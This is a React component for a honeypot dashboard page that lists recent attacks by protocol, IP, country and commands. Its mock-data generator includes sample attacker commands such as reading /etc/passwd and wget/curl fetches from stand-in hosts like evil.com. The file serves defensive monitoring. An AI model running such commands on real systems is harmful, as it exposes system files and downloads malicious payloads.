import React, { useState, useEffect } from 'react';
import { AlertTriangle, Filter, RefreshCw, Terminal, Clock, MapPin } from 'lucide-react';
import { getRecentAttacks } from '../api';

function Attacks() {
  const [attacks, setAttacks] = useState([]);
  const [loading, setLoading] = useState(true);
  const [selectedProtocol, setSelectedProtocol] = useState('');
  const [selectedAttack, setSelectedAttack] = useState(null);

  useEffect(() => {
    fetchAttacks();
    const interval = setInterval(fetchAttacks, 15000);
    return () => clearInterval(interval);
  }, [selectedProtocol]);

  const fetchAttacks = async () => {
    try {
      const data = await getRecentAttacks(100, selectedProtocol || null);
      setAttacks(data.attacks || []);
      setLoading(false);
    } catch (err) {
      console.error('Error fetching attacks:', err);
      // Mock data
      setAttacks(generateMockAttacks());
      setLoading(false);
    }
  };

  const generateMockAttacks = () => {
    const protocols = ['ssh', 'http', 'https', 'ftp'];
    const countries = ['China', 'Russia', 'United States', 'Brazil', 'India', 'Germany'];
    const usernames = ['root', 'admin', 'user', 'test', 'ubuntu', 'pi'];
    const commands = [
      'cat /etc/passwd',
      'wget http://malware.site/bot.sh',
      'uname -a',
      'whoami',
      'curl http://evil.com/payload'
    ];

    return Array.from({ length: 50 }, (_, i) => ({
      id: `attack-${i}`,
      timestamp: new Date(Date.now() - i * 60000 * Math.random() * 10).toISOString(),
      source_ip: `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`,
      node_id: `honeypot-${protocols[i % 2 === 0 ? 0 : 2]}-${(i % 2) + 1}`,
      protocol: protocols[i % protocols.length],
      username: usernames[Math.floor(Math.random() * usernames.length)],
      password: '***',
      commands: Math.random() > 0.5 ? [commands[Math.floor(Math.random() * commands.length)]] : [],
      country: countries[Math.floor(Math.random() * countries.length)]
    }));
  };

  const formatTime = (timestamp) => {
    if (!timestamp) return 'N/A';
    return new Date(timestamp).toLocaleString();
  };

  const getProtocolBadge = (protocol) => {
    const badges = {
      ssh: 'badge-critical',
      http: 'badge-high',
      https: 'badge-medium',
      ftp: 'badge-low'
    };
    return badges[protocol] || 'badge-low';
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex items-center justify-between">
        <h1 className="text-2xl font-bold text-white flex items-center">
          <AlertTriangle className="w-6 h-6 mr-3 text-cyber-red" />
          Recent Attacks
        </h1>
        <div className="flex items-center space-x-4">
          {/* Protocol Filter */}
          <div className="flex items-center space-x-2">
            <Filter className="w-4 h-4 text-gray-400" />
            <select
              value={selectedProtocol}
              onChange={(e) => setSelectedProtocol(e.target.value)}
              className="bg-cyber-gray border border-cyber-blue/30 rounded px-3 py-2 text-white"
            >
              <option value="">All Protocols</option>
              <option value="ssh">SSH</option>
              <option value="http">HTTP</option>
              <option value="https">HTTPS</option>
              <option value="ftp">FTP</option>
            </select>
          </div>
          
          {/* Refresh Button */}
          <button
            onClick={fetchAttacks}
            className="flex items-center px-4 py-2 bg-cyber-blue/20 text-cyber-blue border border-cyber-blue/50 rounded hover:bg-cyber-blue/30 transition-colors"
          >
            <RefreshCw className="w-4 h-4 mr-2" />
            Refresh
          </button>
        </div>
      </div>

      {/* Stats Bar */}
      <div className="grid grid-cols-4 gap-4">
        <div className="cyber-card p-4 text-center">
          <div className="text-2xl font-bold text-white">{attacks.length}</div>
          <div className="text-gray-400 text-sm">Total Shown</div>
        </div>
        <div className="cyber-card p-4 text-center">
          <div className="text-2xl font-bold text-cyber-red">
            {attacks.filter(a => a.protocol === 'ssh').length}
          </div>
          <div className="text-gray-400 text-sm">SSH Attacks</div>
        </div>
        <div className="cyber-card p-4 text-center">
          <div className="text-2xl font-bold text-cyber-yellow">
            {attacks.filter(a => a.protocol === 'http').length}
          </div>
          <div className="text-gray-400 text-sm">HTTP Attacks</div>
        </div>
        <div className="cyber-card p-4 text-center">
          <div className="text-2xl font-bold text-cyber-blue">
            {new Set(attacks.map(a => a.source_ip)).size}
          </div>
          <div className="text-gray-400 text-sm">Unique IPs</div>
        </div>
      </div>

      {/* Attacks Table */}
      <div className="cyber-card overflow-hidden">
        {loading ? (
          <div className="p-8 text-center text-gray-400">Loading attacks...</div>
        ) : (
          <div className="overflow-x-auto">
            <table className="cyber-table">
              <thead>
                <tr>
                  <th>Time</th>
                  <th>Source IP</th>
                  <th>Country</th>
                  <th>Protocol</th>
                  <th>Node</th>
                  <th>Username</th>
                  <th>Commands</th>
                </tr>
              </thead>
              <tbody>
                {attacks.map((attack, idx) => (
                  <tr 
                    key={attack.id || idx}
                    className="cursor-pointer hover:bg-cyber-blue/10"
                    onClick={() => setSelectedAttack(attack)}
                  >
                    <td className="text-gray-400 text-sm">
                      <div className="flex items-center">
                        <Clock className="w-3 h-3 mr-2" />
                        {formatTime(attack.timestamp)}
                      </div>
                    </td>
                    <td className="font-mono text-cyber-blue">{attack.source_ip}</td>
                    <td>
                      <div className="flex items-center text-gray-300">
                        <MapPin className="w-3 h-3 mr-1" />
                        {attack.country || 'Unknown'}
                      </div>
                    </td>
                    <td>
                      <span className={`badge ${getProtocolBadge(attack.protocol)}`}>
                        {attack.protocol?.toUpperCase()}
                      </span>
                    </td>
                    <td className="text-gray-400">{attack.node_id}</td>
                    <td className="font-mono text-cyber-yellow">{attack.username || '-'}</td>
                    <td>
                      {attack.commands?.length > 0 ? (
                        <span className="badge badge-critical">
                          <Terminal className="w-3 h-3 inline mr-1" />
                          {attack.commands.length} cmd(s)
                        </span>
                      ) : (
                        <span className="text-gray-500">-</span>
                      )}
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </div>

      {/* Attack Detail Modal */}
      {selectedAttack && (
        <div 
          className="fixed inset-0 bg-black/50 flex items-center justify-center z-50"
          onClick={() => setSelectedAttack(null)}
        >
          <div 
            className="cyber-card p-6 max-w-2xl w-full mx-4 max-h-[80vh] overflow-y-auto"
            onClick={e => e.stopPropagation()}
          >
            <div className="flex items-center justify-between mb-4">
              <h3 className="text-xl font-bold text-white">Attack Details</h3>
              <button 
                onClick={() => setSelectedAttack(null)}
                className="text-gray-400 hover:text-white"
              >
                ✕
              </button>
            </div>
            
            <div className="space-y-4">
              <div className="grid grid-cols-2 gap-4">
                <div>
                  <label className="text-gray-400 text-sm">Source IP</label>
                  <p className="font-mono text-cyber-blue text-lg">{selectedAttack.source_ip}</p>
                </div>
                <div>
                  <label className="text-gray-400 text-sm">Country</label>
                  <p className="text-white">{selectedAttack.country || 'Unknown'}</p>
                </div>
                <div>
                  <label className="text-gray-400 text-sm">Protocol</label>
                  <p><span className={`badge ${getProtocolBadge(selectedAttack.protocol)}`}>
                    {selectedAttack.protocol?.toUpperCase()}
                  </span></p>
                </div>
                <div>
                  <label className="text-gray-400 text-sm">Target Node</label>
                  <p className="text-white">{selectedAttack.node_id}</p>
                </div>
                <div>
                  <label className="text-gray-400 text-sm">Timestamp</label>
                  <p className="text-white">{formatTime(selectedAttack.timestamp)}</p>
                </div>
                <div>
                  <label className="text-gray-400 text-sm">Username</label>
                  <p className="font-mono text-cyber-yellow">{selectedAttack.username || '-'}</p>
                </div>
              </div>

              {selectedAttack.commands?.length > 0 && (
                <div>
                  <label className="text-gray-400 text-sm">Commands Executed</label>
                  <div className="bg-black/50 rounded p-3 mt-1 font-mono text-sm">
                    {selectedAttack.commands.map((cmd, i) => (
                      <div key={i} className="text-cyber-green">
                        $ {cmd}
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </div>
          </div>
        </div>
      )}
    </div>
  );
}

export default Attacks;
